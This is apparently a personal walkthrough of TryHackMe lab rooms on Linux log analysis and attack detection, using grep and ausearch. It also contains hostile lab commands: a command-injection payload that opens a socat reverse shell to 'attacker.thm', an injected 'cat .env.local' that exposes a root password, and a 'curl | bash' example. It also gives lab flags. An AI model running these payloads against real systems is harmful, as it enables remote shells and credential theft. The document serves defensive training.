**### LINUX LOGGING**

**### LINUX LOGGING**

 Linux distributions include the likes Debian, Ubuntu, CentOS, or RHEL. U nlike window thta require specialtools like event veiwerr to log events, Linux log events in plain text file and store those evnt in the  /var/log folder.

For the sake of thise projcet i will using the vm and log  attached to TRYHACKME room for this project.
let  start reading content of the syslog provided by using the **_cat command cat /var/log/syslog |head_**  the head command display the first 10 line of the logs.

<img width="484" height="255" alt="linux logging " src="https://github.com/user-attachments/assets/4df4c79d-2bc2-41fc-bab4-dfc666223472" />

In linux, we can also filter log to search for a particulate string by using the **_Grep_** command as shown in the screenshot below  filtering for the log with keyword **_CRON_** with  the command **_cat command cat /var/log/syslog |grep CRON_** 

<img width="495" height="391" alt="LINUX LOGGING " src="https://github.com/user-attachments/assets/546a8586-cbfb-4ef3-904e-f7828cfa3bbe" />

I will be parctising with the tasks  below :

**TASK 1 : Use the /var/log/syslog file on the VM to answer the questions.
Which time server domain did the VM contact to sync its time?**

For this task i will filter the log to search for network time protocol(ntp) of the server using the command  cat command cat /var/log/syslog | grep -i ntp where -i indicate the filter should not conside ths upper/lower case as shown in the screenshot below the  time syn domain is **_ntp.ubuntu.com_**

<img width="483" height="401" alt="Linux logging task 1" src="https://github.com/user-attachments/assets/38c66ccd-bf78-4e7b-a601-45788f585102" />

**TASK 2: What is the kernel message from Yama in /var/log/syslog?**

In this task  i did the saethimg buy filterin g for the keyword Yama with the command **_cat /var/log/syslog | grep Yama_**  which reveal the mesaage to be  **becoming mindfull** as shown in the screenshot below:

<img width="420" height="169" alt="linux logging task 2" src="https://github.com/user-attachments/assets/e93f2a83-81c4-4a41-816b-5ecd20d2827e" />

**### AUTHENTICATION LOGS IN LINUX**

In Linux authentiction log are stored in the  **/var/log/auth.log**  or the **var/log/secure**. This can also store the  user management events.
For instance to search  for the login and logout detail we can make use of the command _**cat /var/log/auth.log |grep -E 'opened session |closed session'**_ 
as shown in the screenshop below:

<img width="489" height="344" alt="LINUX AUTH  " src="https://github.com/user-attachments/assets/e1bb4d8e-40a7-49ab-be12-35eef5d6b656" />

To look for SSH authentication  i make use of the command _**cat /var/log/auth.log | grep "sshd" | grep -E 'Accepted  | failed'**_ 
As shown in the screenshot below:

<img width="485" height="104" alt="linux auth " src="https://github.com/user-attachments/assets/7a0d962c-2a5d-49d9-82a1-9a1e35c7fee7" />

As stated earlier , Linux can ualso be use fro user management purposes  sunce as , user added or remove , paswrd change, etc.

in this case we can use the command  **_cat /var/log/auth.log  | grep -E  (passwd|useradd|userdel|usermod) \[_**  where the \[ indicated the grep to searh for the exact words in the command as shown in the screenshot below:


<img width="489" height="190" alt="linx user management" src="https://github.com/user-attachments/assets/d1954827-e38d-4bec-9ddc-3353126ae6cd" />

Lastly we can sue linus to search for command that make use of adminstrative access like Sudo. by using the command  **_cat /var/log/auth.log |grep -E 'COMMAND='_** as shown in the screenshot below:

<img width="485" height="246" alt="linux sudo" src="https://github.com/user-attachments/assets/04e731aa-072d-48ae-aaa9-986a6cd0ebe8" />
I wil be attemptimg the task provided by try hack me log;

**TASK 1: Which IP address failed to log in on multiple users via SSH?**

In thsi task i make use of the command **_cat /var/log/auth.log | grep "sshd" |grep -E Accepted|Failed_** This reveal the IP adress to be **10.14.94.82**

**TASK 2: Which user was created and added to the "sudo" group?** 
In this task i make use of the  command **_cat /var/log/auth.log | grep -E '(useradd|usermod)\['_** . This reveal   the user  created and added to the priveledge group to be **xerxes** as shown in the screenshot below:

<img width="489" height="136" alt="linus auth task 2" src="https://github.com/user-attachments/assets/78b9907f-0ba5-401c-8f1e-49b39a776c1a" />

Linux keeps track of many other events scattered across files in /var/log  those event  Linux include :

**/var/log/kern.log:  Kernel messages and errors, useful for more advanced investigations
/var/log/syslog (or /var/log/messages): A consolidated stream of various Linux events
/var/log/dpkg.log (or /var/log/apt): Package manager logs on Debian-based systems
/var/log/dnf.log (or /var/log/yum.log): Package manager logs on RHEL-based systems**

In order to investigate a specific application or programme, for instance  analyze database logs to see which queries were run, mail logs to investigate phishing, container logs to catch anomalies, and web server logs to know which pages were opened, when, and by whom or to analyse a typical Nginx web server logs using the command  **_cat /var/log/Nginx/access.log_**

Linux can also be use to investigate Bash history using the command  **_cat /home/ubuntu/.bash_history_**

<img width="325" height="121" alt="Bash history" src="https://github.com/user-attachments/assets/1b2d156d-c829-47fe-b0d5-dc26213b4879" />

I will be attempting the Tryhack me task below:

**TASK 1:According to the VM's package manager logs,
which version of unzip was installed on the system?**

 In this tasl i will be dealing with package manager  which linux always store in the dpkg log file as stated above. i make use of the **_command cat /var/log/dpkg.log |grep unzip_**
 which reveal version used to be 6.0-28ubuntu4.1 as shown in the screenshot below:

<img width="481" height="242" alt="linu package manage task 1" src="https://github.com/user-attachments/assets/8f0c2957-f7ab-4371-99ea-961505289e86" />

**AUDIT DAEMON**
This is a runtime monitpring solutions in linux. the monitoring rules-instruction are saved in the /etc/audit/rules.d/ that define which system calls to monitor and which filters to apply:

<img width="1138" height="270" alt="678ecc92c80aa206339f0f23-1754957982954" src="https://github.com/user-attachments/assets/354ac830-d25f-4f37-a6d0-f550e89957d6" />

Generate login can be veiw innthe real time in **/var/log/audit/audit.log**, But using the **_ausearch_** command make it more easier for readabilty and  it provide filtering option. 

Exmaples: **ausearch -i -k proc_wget**__

where : 
_**ausearch -•** used to query and search the Linux Audit daemon (auditd) log files.
**-i -(nterprete):**  convert numeriacl value to human readable format
**-k:(Key**)- Filters the audit logs to show only events tagged with the custom key we are filtering for_ 

I will be attemptingbthe task below using log provided by  tryhackme vm:

**TASK 1:  When was the secret.thm file opened for the first time? (MM/DD/YY HH:MM:SS)
Note: Access to this file is logged with the "file_thmsecret" key.**
In this task i make use of the  command **_ausearch -i -k file_thmsecret | grep 'secret'_** i.e filter for "secret" inside the file "file_thmsecret. this  as shown in the screen shot below:

<img width="484" height="266" alt="AUDIT DAMON TASK 1" src="https://github.com/user-attachments/assets/27dfa0c3-2eef-47c7-b09a-76e4906b30d9" />

The proces created for file opening is deignated by SYSCAL in linux at  **08/13/25 18:36:54**

**TASK 2: What is the original file name downloaded from GitHub via wget?
Note: Wget process creation is logged with the "proc_wget" key.**

In this task i make use of the command**_ ausearch -i -k  proc_wget |grep   github_**  ie search for github in the downloaded file loged as proc_wget as shown in the screenshot below

<img width="483" height="104" alt="AUDIT DAMON TASK 2" src="https://github.com/user-attachments/assets/74d28be0-8e1f-4577-9db5-e5e4a5aad915" />

Looking at the output, the EXECVE indictate file modifiction which reveal the first name to be **_naabu_2.3.5_linux_amd64.zip_** 

**TASK 3: Which network range was scanned using the downloaded tool?
Note: There is no dedicated key for this event, but it's still in auditd logs.**

In this task, simce there is no specific rule for this event. All i just need to do is to check the **_/var/log/audit/audit.log._**  using the command  since we already know thw downloaded file is **naabu**

**_cat /var/log/audit/audit.log |grep naabu_** 
 
As shown in the screenshot below the IP range is **192.168.50.0/24**

<img width="484" height="230" alt="AUDIT DAMON TASK 3" src="https://github.com/user-attachments/assets/9d2eb0a5-5986-4a03-9489-659b7cda50e9" />

TAKE AWAYS

- Linux logging can be chaotic, but it often stores enough details to detect the threat
- Logs are kept in /var/log/ folder by default and are usually stored in plain text
- The top three log sources for SOC are auth.log, app-specific logs, and runtime logs
- Bash history is unreliable for SOC; better use auditd or an alternative solution

**### LINUX  DETECTION**

The most common initial access for Linuxis via an exposed SSH, much like with RDP on Windows, SSH is both powerful and often poorly defended

Risk involve with SSH are :

- Threat actors access a service or source code where private SSH keys have been stored(Like a GitHub repository or Ansible automation server containing SSH credentials)
- Threat actors steal SSH keys to a server by infecting an admin's laptop with a data stealer
- An IT admin sets a weak SSH password for a quick test and forgets to revert the changes
- An IT support enables SSH for a contractor who sets the password to "12345678"
- A network engineer accidentally exposes an old, insecure SSH server to the Internet

TASK 1: **For this task, open the VM and remind yourself how to work with SSH logs.
When did the ubuntu user log in via SSH for the first time?**

For this task, i  make use of the k nowledge in the previos task for filtering logs in linux with the grep command  to search for the date ubuntu ws first logged in, using the command **_cat /var/log/auth.log |grep "sshd"| grep 'Accepted"_** pleasse note that thiscommand will only carter for succesfull logings:
 As shown in the screenshop below the date is _**2024-10-22**_ 

<img width="523" height="227" alt="LINUX THREATH DETECTION TASK 1" src="https://github.com/user-attachments/assets/31d917cc-cdb0-4d7a-82f9-a18498aefe72" />

considering  port 50303 ssh2  which is aan entry from an SSH server authentication log  indicating an SSH version 2.

**TASK 2: Did the ubuntu user use SSH keys instead of a password for the above found date? (Yea/Nay)**
The answer to this is yes considering the screenshot above, the user make use of the key as the hash of the key can be find in the log above.

**### DETECTING AN SSH ATTACK**
Factors that can result to SSH breach are:
 Public SSH access to the server,
 Password-based authentication
Weak password for users.

Detecting SH Threat on LINUX i can be done by listing all successful SSH logins and analyzing intresting field and invetigate by :
**Username:** Who owns the user? Is it expected for them to log in at this time and from this IP?
**Source IP:** What does tool like Virustotal, nslookup and other tools say about the IP? Is it trusted or malicious?
**Login history:** Was the login preceded by brute force or other suspicious system events?
**Next steps:** Is the login suspicious? Should I analyze user actions following the login?

**TASK 1:Try to uncover the breach that started via SSH password brute force!
For this task, continue with the /var/log/auth.log on the VM.**

For this task i  read the file usimgbthe command Cat /var/log/auth.log |grep "sshd" |grep 'Accepted |Failed'
This reveal date the attacker start bruteforcimg the ssh password to be  **_2025-08-21_** as shown in the screenshot below:

<img width="556" height="396" alt="linux ssh attcke task 1" src="https://github.com/user-attachments/assets/c3795a3e-f583-4d35-b4c8-b72f37c3bcbf" />

**TASK 2: Which four users did the botnet attempt to breach?
Answer Format: Separate by a comma, in alphabetical order.**

In the me  screenshot above, investigation reveal that, the bot attempt to login  into the account of **_root, roy, sol, user_** as shown in the  screenshot below:

<img width="479" height="396" alt="linux ssh attcke task 2" src="https://github.com/user-attachments/assets/b1928c99-ad93-4ef1-b0e1-220d123dba52" />

**TASK 3: which IP managed to breach the root user?**
From the  investigation, the botnet later successfully breach the root user uning the IP address **_91.224.92.79_** as shown in the screenshot below:

<img width="489" height="426" alt="linux ssh attcke task 3" src="https://github.com/user-attachments/assets/60dd409f-ed71-4584-b12f-39c787f0fdc6" />

**### LINUX AND PUBLIC SERVICE**

Linux host a lot of public facing service provides likenserver, application, emial server, web servers. Any compromised by all this service put the linux server itself at risk.
The publise service like application have logs which we can use for investigating and incident such log include:

**_Use web logs to detect a variety of web attacks
Use database logs to detect suspicious SQL queries
Use VPN logs to detect abnormal VPN login events
Refer to other logs for specific events like bank transactions_**


**### PRACTICALS**

**Can you analyse TryPingMe web logs to detect the attacker's actions?
Use /var/log/nginx/access.log on the VM to answer the questions.**

**TASK 1: What is the path to the Python file the attacker attempted to open?**

In this task, i ope the log with the cat command **_cat  /var/log/nginx/access.log_** which reveal the log and show the phytom fikle the remote attacker was trying to open  as shown in the screenshot below:

<img width="474" height="292" alt="linux public service task 1" src="https://github.com/user-attachments/assets/43a0170f-f9d3-4419-99ad-66b3fe152fb1" />

**TASK 2: Looking inside the opened file, what's the flag you see there?**

In this task  i made use of the cat command to read the file which reveal the flag as shown below:

<img width="475" height="311" alt="linux public service task 2" src="https://github.com/user-attachments/assets/728b1ecb-0f80-41bd-a992-2cd9d60c1e76" />

**### Process tree analysis in Linux**

Attcck investigation can be done mostly by searching the application logs,which i not always available or helpfull. in such case , th  universal approach to unwrapping the Initial Access i the **Process tree analysis**, by investigating each log  with its respective PID.
This can be done by using the **_ausearch_** command  and then search for the suspicious  --PID untill we get to PID 1 which  reveal the OS process.

**PRACTICALS:**
 
**TASK 1: What is the PPID of the suspicious whoami command in the TryPingMe breach?**

In this task, i make use of the **_ausearch_** command to serch for the the log with **_whoami_** command  as 
**_ausearch -i  -x whoami_** this reveal the Parent process id for the command to be 1018 as shown in the screeenshot below:

<img width="478" height="122" alt="linux process tree task 1" src="https://github.com/user-attachments/assets/025040b8-bd76-4dc0-8068-77ddf3d840b7" />

**TASK 2: Moving up the tree, what is the PID of the TryPingMe app?**

As discussed above after i discoverr the parent proces id , i went further to search for the Process id using the **_ausearch -i --pid 1018_** which reaveal the process id to be 577 a shown in the screenshot below:

<img width="469" height="139" alt="linux process tree task 2" src="https://github.com/user-attachments/assets/3481f1fd-921a-4e62-99ce-518a59628c7a" />
  
**TASK 3 : Which program did the attacker use to open a reverse shell?**
For this task i ausearch for  the pid to get the process informationn on twhich program is used to execute the reverse shell as shown in nthe screenshot below 

<img width="477" height="155" alt="linux process tree task 3" src="https://github.com/user-attachments/assets/948578f6-2a8e-43de-80a7-0b27b4e0f876" />

**Human led attack (Phishing &USB)**
Although Phishing and usb bait is more peculiar to window, as linu is for more technical users, still human led attack is still reamin a risk.[ Suply chain  compromise](https://attack.mitre.org/techniques/T1195/) is another risk to be consider in LINUX, it will affect the software first then, infect all its users with the malicious update. Since a typical Linux server uses hundreds of software dependencies maintained by different developers, the attack can come from anywhere, anytime. 

Example of human led attack are 👍 
1: An IT member looks for a solution to a server issue and desperately tries this script found in a forum: curl ### **https://shadyforum.thm/fix.sh | bash** thi resukt  to downloading a malware that will afftec the server.

2: A developer wants to install a Python **_"fastapi"_** package on the server, but mistypes a single letter: **_pip3 install fastpi_**  The mistyped package was malware, deliberately prepared and published by threat actors  ()typosquating)


**### LINUX DISCOVERY:**
Most initial access in lInux is done by Botnet, if  they access was undiscovered they then handle  it to human attacker who take it up from there.
When human attacker took over, the first thing they do is to discover where they actualy are, and what is available to steal, some of the command below are the command the human attacker make use of after initail access by botnet.

<img width="471" height="229" alt="discovery command" src="https://github.com/user-attachments/assets/f798623d-a199-4822-94c0-ac657f96861b" />

I will be making use of the cloud discovery command   **_systemd-detect-virt_** to reveal which cloud service or sandbox  in use  shown in the screenshot below 

<img width="477" height="31" alt="Linux discovery Task 1" src="https://github.com/user-attachments/assets/d419e692-6d0c-464e-81d0-71a60de4afcd" />

**TASK 2: Look for EDR or antivirus processes.What is the full path to the detected antimalware binary?**

For  this task i make use of the command ps aux to look for process creation. which reveal the path to be **_/var/lib/ultrasec/malscan_** as shown in the screenshot below:

<img width="474" height="382" alt="Linux discovery Task 2" src="https://github.com/user-attachments/assets/8ecfb5c7-ebbe-4347-b68d-56dc56c8e988" />

After  Initail discovery stage, threat actor  focus more on their objectivess.data  stealer focus on data/password to collect ,, cryprominer  start querying theCPU/GPU or botnet scan for nw victims the common command is tabulated below:

<img width="530" height="200" alt="INITIAL DISCOVERY CMD" src="https://github.com/user-attachments/assets/9d9e0ec9-c6cd-4660-a6c2-2ae41c49ec64" />

The best  way to discover this commsnd is to create and audit scrip that look for it or ausearch for the suspicios coomand. The only challenge is how to discover if  the command is legitimate or its from a athreat  actors.

**### PRACTICAL TASK:**

**TASK 1: What is the path of the script that initiated the "hostname" command?**

For this task, the first step is to look for the proces ID  of the log with hostname using the command **_ausearch -i -x hostname_** 
This reveal the PPID to be 3771.  this also reveal that the hostnme log is in the directory /home/itsupport/
 i ausearch for the Parent process id to find the process id of the command  with ausearch -i --ppid 3771

<img width="481" height="146" alt="INITIAL DISCOVERY task 1a" src="https://github.com/user-attachments/assets/ff0b8c91-7ab0-41e4-9d03-1f63bf18c129" />

<img width="479" height="129" alt="INITIAL DISCOVERY task 1b" src="https://github.com/user-attachments/assets/6757d65b-3cf0-4e83-857c-e5498f2b500e" />

The next step is to look into the  directory  to check for the command hostname by listing all files in the directory using the commnand **_ls -la /home/itsupport/_** as shown in the screenshot below. i also notice tht permision to list those file was denies untill i use an admin access with the **_sudo_** command  as shown in the screenshot below:

<img width="485" height="189" alt="INITIAL DISCOVERY task 1c" src="https://github.com/user-attachments/assets/a78e2217-067e-4000-b9db-4223e4159c1f" />

As shown above the  only script  in the directory is the **_debug.sh_** which make us finalised  the path to be **_/home/itsupport/debug.sh._**

**TASK 2: What was the last Discovery command launched by the script?**

Since i have identify the screip nme to be debug.sh   and the path is **_/home/itsupport/debug.sh_** using the  cat command as shown in the screenshot below
 i was not permited untill  i use admin access with **_sudo cat /home/itsupport/debug.sh_** which reveal the last command to be **_ps -eo pid,ppid,cmd,%mem,%cpu --sort=-%cpu_**

<img width="485" height="304" alt="INITIAL DISCOVERY task 2" src="https://github.com/user-attachments/assets/cee49d48-4b50-4b9e-884f-479ef11e9c86" />

**TASK 3:  Looking at the script content, what's the email of the script author?**
Looking at the content of the debug.sh script, the emil of the author is **_greg@tryhackme.thm_** as shown in the screenshit below:

<img width="484" height="289" alt="INITIAL DISCOVERY task 3" src="https://github.com/user-attachments/assets/f2e28521-0ab2-4a85-8328-f5919d4cd40e" />

**### HACK AND FORGET ATTACK**

We can categorise attacker  into 2 major parts
**1: Hack and Forget
2: targetted attack**

After the initial access threat actors can initiate their attack s with 3 different missions which are :

- **Install Cryptominer:** Earn money by using the victim's CPU/GPU to mine cryptocurrency
- **Enroll to Botnet:** Add the victim to a botnet (e.g. [Mirai](https://blog.cloudflare.com/inside-mirai-the-infamous-iot-botnet-a-retrospective-analysis/#:~:text=At%20its%20peak%2C%20Mirai%20infected%20over%20600%2C000)) and use it for tasks like DDoS
- **Use as Proxy:** Use the victim to send phishing, host malware, or route the attacker's traffic.

Attscker cn comtinue their attack by downloadig crypto miner intp the victim linux system to earn through crypto-curency i.e ingress tools transfer(Adversaries may transfer tools or other files from an external system into a compromised environment).
They can do this  with the followimg commands:

<img width="482" height="181" alt="Hack and forget" src="https://github.com/user-attachments/assets/2d947d0d-81af-429b-a8b7-ded481a2321c" />


**For this task, look for commands on the VM that may indicate Ingress Tool Transfer.

TASK 1: From which domain was the Elastic agent downloaded?**
For this task, i need to search for the elastic downloaded woth the wgetbor curl command. i will be making use of the command  **_ausearch -i -x wget_** which reveal the domain  to be **_artifacts.elastic.co_**  as shoen in the screensht below

<img width="497" height="253" alt="HACK AND FORGET TASK 1" src="https://github.com/user-attachments/assets/b0989b32-30fd-4e29-8bd3-f76d3a920a95" />

**TASK 2:  What is the full path to the downloaded "helper.sh" script?**

This task follow the same command but in this i made use of the curl command  a **_ausearch -i -x  curl_**  which reveal the path to be **_/var/tmp/helper.sh_** as shown in the screenshit below:

<img width="476" height="173" alt="HACK AND FORGET TASK 2" src="https://github.com/user-attachments/assets/9c79dd4a-0bd4-4aac-b75f-4c90f5d3b51f" />

**### DOTA 3 MALWARE ANALYSIS IN LINUX**

Dota3 is a malware of the dota family. It is based on a botnet that attacks weak SSH servers using dictionaries with default or common credentials. once they obtain a valid authentication, they execute a series of commands to obtain some information about the compromised system, such as number of CPU cores, cron tasks, or memory information. Also, they change the user password to a random string where they store it in /tmp/up.txt. Finally, with the goal of maintaining persistence with the compromised host they add their ssh key into the user’s authorized_keys.

Dota3 initial access start with the steps below

**_- Thousand of botnet of different ip spread accross different coumtry scan the internet for system with  openSSH.
- The botnes bruteforce the systam mainly targeting the root user and trying the top 1000 weak passwords.
- Upon sucessfully guesed the password, one of the botnet hosts accesses the victim via SSH and continues the attack._**

DETECTING AN DOTA3 ATTACK: Since this malware attack initial acces start from week SSH we can  detct them  by investigating the authentication log withnthe comand **_cat /var/log/auth.log | grep "Accepted"_** or  throigh the f Auditd Process Logs:  with the command ausearch -i -x [command].

PRACTICAL TASK:

For this task, try detecting a similar cryptominer infection chain in the VM!
Open the /home/ubuntu/scenario folder and use the logs inside to answer the questions.

**TASK 1: Which IP address managed to brute-force the exposed SSH?**
For this task, simce i am looming for an succesfull SSH login, i will have to invetigate from tyhe auth.log in nthe directory with the command **_cat  /home/ubuntu/scenario/auth.log  | grep 'Accepted'_** which reveal the IP addres to be **45.9.148.125** as shown innthe screenshot below:

<img width="486" height="152" alt="DOTA3 TASK 1" src="https://github.com/user-attachments/assets/3e15058c-34ba-4a37-b58c-d88a4b3799a5" />

**Which command did the attacker use to list the last logged-in users?**|

For this task,  make use of the command  to read the audit.log looking for  the last Executive command with the following command  **_cat /home/ubuntu/scenario/audit.log | grep "type=EXECVE" | grep  "last"_** which reveal the command used to be **_last_** as  shown in the screenshit below:

<img width="474" height="107" alt="DOTA3 TASK 2" src="https://github.com/user-attachments/assets/727f4747-b0e7-4ca0-9960-ff5ee826c49f" />

**TASK 3: Which three EDR processes did the attacker look for with "egrep"?
Answer Format: Separated by a comma, in alphabetical order.**

 For this task, i make use of the command  **_cat   /home/ubuntu/scenario/audit.log  |grep "type=EXECVE" | grep "egrep"_**
 which reveal the EDR procesess to be **_ds_agent,falcon,sentinel_** as shown in the screenshot below:

<img width="473" height="83" alt="DOTA3 TASK 3" src="https://github.com/user-attachments/assets/a8cad585-e669-4a6b-9cb9-9cd8828f192f" />

**### DOTA3 CRYPTOMINER SETUP**

After initail access vi SSH,  threat actors only need to upload cryto mininig tool through the **SCP command**  _( scp dota3.tar.gz ubuntu@victim:/tmp)_ which will be unpack in the **/tmp** folder.. They name the dirctories a=in suche a way to discorage further investigation.The last step is for attacker to execute 2 binaries from the achive i.e the **tsm** and the **initall**.
 The tsm  is a customized network scanner that probes the internal network for other systems with exposed SSH services. The second, initall, is an XMRig cryptominer that loads the victim's CPU to generate revenue for the attackers. Theses two binarie are alwasy lunch with command **_nohup_**


**_**Auditd logs**: Creation of untrusted, hidden files and folders in the /tmp directory
Auditd logs: Creation of files named like known malware, such as dota3.tar.gz
Auditd logs: Usage of commands often observed in attacks, such as nohup
Network traffic: SSH port scan of the whole 192.168.* and 172.16.* networks
EDR solution: The XMrig cryptominer binary is blocked by most EDRs_**

**### PRACTICAL TASK**

**What is the name of the malicious archive that was transferred via SCP?**

For thi task, i make us of the ausearch command  again as **_ausearch -i -if /home/ubuntu/scenario/audit.log_** which reveal the name of the transfer file to be  **kernupd.tar.gz** as shown in the screenshot below:

<img width="480" height="355" alt="DOTA3 cryptominer task 1" src="https://github.com/user-attachments/assets/fd833f02-4453-4008-86a4-6e06ddc152ca" />


**TASK 2: What was the full command line of the cryptominer launch?**
For this task, i make use pof the ausearch commnd and grep command to search for the  **_nohup_** command since i  i know the command threat actor use to install the bonary uing the command   **_ausearch -i -if   /home/ubuntu/scenario/audit.log |grep nohup_** this reveal the  path to be **_nohup /tmp/.apt/kernupd/kernupd_**  as shown in the screnshot below:

<img width="495" height="376" alt="DOTA3 cryptominer task 2" src="https://github.com/user-attachments/assets/b75ec37d-3af7-4b3a-99e6-f497a1a44d48" />

**TASK 3: Which IP address range did the attacker scan for an exposed SSH?
Answer Example: 10.0.0.1-10.0.0.126.**

For this task i make use of the command **_sudo grep -En "10.10" /home/ubuntu/scenario/* 2>/dev/null || true_** which search for Ip address of that range in the directories which reveal the ip range  as **_10.10.12.1-10.10.12.10_** as shown in the screenshot below:

<img width="478" height="214" alt="DOTA3 cryptominer task 3" src="https://github.com/user-attachments/assets/67ff57fb-a29e-424b-8d3a-a2879265e9bc" />

**### REVERSE SHELL**

For every initial access, threat actors face  challenge like Buggy command output, execution delays and timeouts, rate limits, network restrictions. to address this hinderances, the threat actor  establish **a reverse shell** - a session from the victim to the attacker, a more convenient and often the only possible action to continue the attack. i have tabulate below the thre main method of opening reverse shell  on linux.

<img width="485" height="232" alt="Reverse shell " src="https://github.com/user-attachments/assets/3a7d0292-bc3e-44da-a68b-edddd467bc0d" />

**### PRACTICALS**
In this task, use the VM to see how TryPingMe vulnerability works in practice:
    - Access TryPingMe through your browser or AttackBox at http://10.48.132.196:8000
    - Access the scenario auditd logs at ausearch -i -if /home/ubuntu/scenario/audit.log

**TASK 1: Run 127.0.0.1 && whoami in the TryPingMe web app.
What output do you see after the ping results?**

For this task , i open trypingme app through the firefox on  **_http://10.48.132.196:8000_** then enter the commnd to ping the IP address 127.0.0.1 and then reveal the user of the system which reveal the output to be to be **_svctrypingme_** as shown in the screenshot below:

<img width="475" height="416" alt="Reverse shell  task 1" src="https://github.com/user-attachments/assets/3e477e2a-69fc-49ee-a26d-9230f93bcbb7" />

**TASK 2: Now try spawning a reverse shell to the imaginary "attacker.thm" address.
Run 127.0.0.1 && socat TCP:attacker.thm:1337 EXEC:sh in the web app.
What is the flag returned in the TryPingMe response?**

For this task i input the command  **_127.0.0.1 && socat TCP:attacker.thm:1337 EXEC:sh_**  on the web application which reveal the flag to be **_THM{revshells_practitioner!}_** as shown in the screenshot below:

<img width="453" height="380" alt="Reverse shell  task 2" src="https://github.com/user-attachments/assets/4f716d76-85c4-44ec-bb2e-1d93b8dd7f03" />

**TASK 3: Now look at the exported auditd logs at /home/ubuntu/scenario.
Which IP spawned a similar reverse shell via the TryPingMe app?**

For this task, i read the audit log of the  directory with the command **_cat /home/ubuntu/scenario/audit.log_**  i scrolled down the log to realised the only IP address present in the log to be **_10.14.105.255_** as shown in th screenshot below:

<img width="959" height="362" alt="Reverse shell  task 3" src="https://github.com/user-attachments/assets/45a0e1dd-a007-4f3a-8ad5-699356371dfe" />

Initial access doesnt really designate that the system is fully compromised, because the compromised user migjt be of low level access tpo sensitive information . so in this case attacker require priveledge esclation.in order to achivce this the attacker need to get the root user through one of the command tabulated below:

<img width="469" height="204" alt="Reverse shell P escalation" src="https://github.com/user-attachments/assets/0bea16f7-fcf2-4dc0-8096-da1be676afa8" />


Detecting  priveldege escalation might be difficult becuse theie are many SUID(Set owner user ID) on executio misconfiguration and software  vulnerbilities. It is always better to look into surrounding events as well. 

**### PRACTICAL**
Continue with the TryPingMe scenario and find out what followed the reverse shell!
You can start the hunt from  /home/ubuntu/scenario/audit.log.

**TASK 1: Which command line was used to look for the "pass" keyword in files?**

For this task i made use of the ausearch command and pipe it to search for the word pass  with the command **_ausearch -i -if /home/ubuntu/scenario/audit.log_** which reveal the command  line in argc a0 =-grep,  a1 = iR, a2 = pass.  and the command is **grep -iR pass** as shown in nthe screenshot  below:

<img width="476" height="133" alt="Reverse shell P escalation task 1" src="https://github.com/user-attachments/assets/19bab732-6d84-4aab-abdb-b18ff38d152b" />

**TASK 2: Which command line was used to escalate privileges to root?**

For this task,i made use of the ausearch command again but pipe it to search for root with the command **_ausearch -i -if /home/ubuntu/scenario/audit.log |  grep root_**  whicj reaveal the command to be **_su root_** as shown in the screenshot below:

<img width="476" height="245" alt="Reverse shell P escalation task 2" src="https://github.com/user-attachments/assets/28ef445d-5e61-4ff6-82e9-531fb976f70f" />

**TASK 3 : Looking at the detected .env file, what was the root password?**
For this task, i make use of tyhe same auseatrch comand to searh for .env file   with **_ausearch -i -if /home/ubuntu/scenario/audit.log | grep .env_**. This reveal the command to be **_cat .env.local_** as shown in the screenshot below:

<img width="473" height="141" alt="Reverse shell P escalation task 3a" src="https://github.com/user-attachments/assets/144ebff0-3b31-406f-a27d-bf2dea293971" />
I  then took this command to trypingme a**_s  127.0.0.1 && cat .env.local_** where the password was reveal as **_nGql1pQkGa_** shown in the screenshot below

<img width="463" height="385" alt="Reverse shell P escalation task 3b" src="https://github.com/user-attachments/assets/60f11dd8-07bf-46f6-aa08-fd93f6d35de2" />

**### Threat Actor persistence on Linux**
Linux servers can run for years without a single reboot and are often left untouched unless something breaks. Some threat actors rely on it and do not rush to establish [Persistence](https://attack.mitre.org/tactics/TA0003/). However, those aiming for long-term access often set up one or two additional backdoors.
1. **Cron Persistence 
2. systemd Persistence**

**CRON PERSISTENCE:**Cron jobs are like scheduled tasks in Windows - they  run a process on schedule and the most popular persistence method. where a threat actore add a new line to the  victim cron job file.

**SYSTEMD PERSISTENCE**Systemd services host the most critical system components. Nowadays, DNS, SSH, and nearly every web service are organized as separate .service files located at /lib/systemd/system or /etc/systemd/system folders. With "root" privileges, you can make your own services, as can the threat actors. 

I have tabulated  below some method of detceting Persistenc both in crons and systemd

<img width="469" height="194" alt="Reverse shell P persistence" src="https://github.com/user-attachments/assets/bd8c0c65-98b0-4ef6-9535-001d03e9f475" />

**### PRACTICALS**

In th**is task, try to detect two persistence methods by using auditd logs.
Once detected, launch the persisted malware (e.g. /bin/malware) and get your flag!**

**TASK 1:What flag did you get after running the malware persisting as a service?**

For this task, my first step is to search for the file that contin the file,  subce we kniw systemd persistence  is always located in the /etc/systemd directory. I  made use of the command _**ausearch -i -f /etc/systemd**_ which reveal the path to the location of the executable malware as **_/etc/systemd/system/tux.service_** as shwon in the screenshot below.

<img width="530" height="335" alt="Reverse shell P persistence tsk 1" src="https://github.com/user-attachments/assets/f1a01eba-17b3-495d-8231-02c9686c9877" />

The next step is to read  the file with **_cat /etc/systemd/system/tux.service_**  which reveal the executable malware path  to be **_/var/lib/misc/tux_** as shown in the screenshot below:

<img width="479" height="110" alt="Reverse shell P persistence tsk 1B" src="https://github.com/user-attachments/assets/819158ea-20f7-472e-a22d-12c81c9d6561" />

To reveal the flag, since i know the flag will alway start with THM insted of read the whole file using the cat command i make use of the grep command to search for THM  with the command **_grep -a THM /var/lib/misc/tux_**  which reveal the flag to be **_THM{hidden_penguin!}_** as shown in the screenshot below:|

<img width="476" height="100" alt="Reverse shell P persistence tsk 1c" src="https://github.com/user-attachments/assets/c039301d-ff68-4bdd-9a4e-8b7b4ab36582" />

**TASK 2: What flag did you get after running the malware persisting as a cron job?**

In this task i make use of the command **_ausearch -i -x cron_**  tpo look for the path to the file which reveal the path to be
**_/var/spool/cron_**   a shown in the screenshot below:

<img width="486" height="269" alt="Reverse shell P persistence tsk 2a" src="https://github.com/user-attachments/assets/cf21c18d-84d8-49fd-a1f9-e9cd9c4dff11" />

I then use the ls (**_ls /var/spool/cron_**)command to list the file which reveal the **crontabs**

i then use the sudo ls (**_sudo ls /var/spool/cron/crontabs_**) which reveal the **roots** as shown in the screenshot below:

<img width="482" height="101" alt="Reverse shell P persistence tsk 2b" src="https://github.com/user-attachments/assets/7b7a886a-322f-4c94-a9b7-260772d31551" />

After this i use admin access to read the root file with **_(sudo cat /var/spool/cron/crontabs/root)_** which reval the path to be **_usr/sbin/phoenix_**  as shown below:

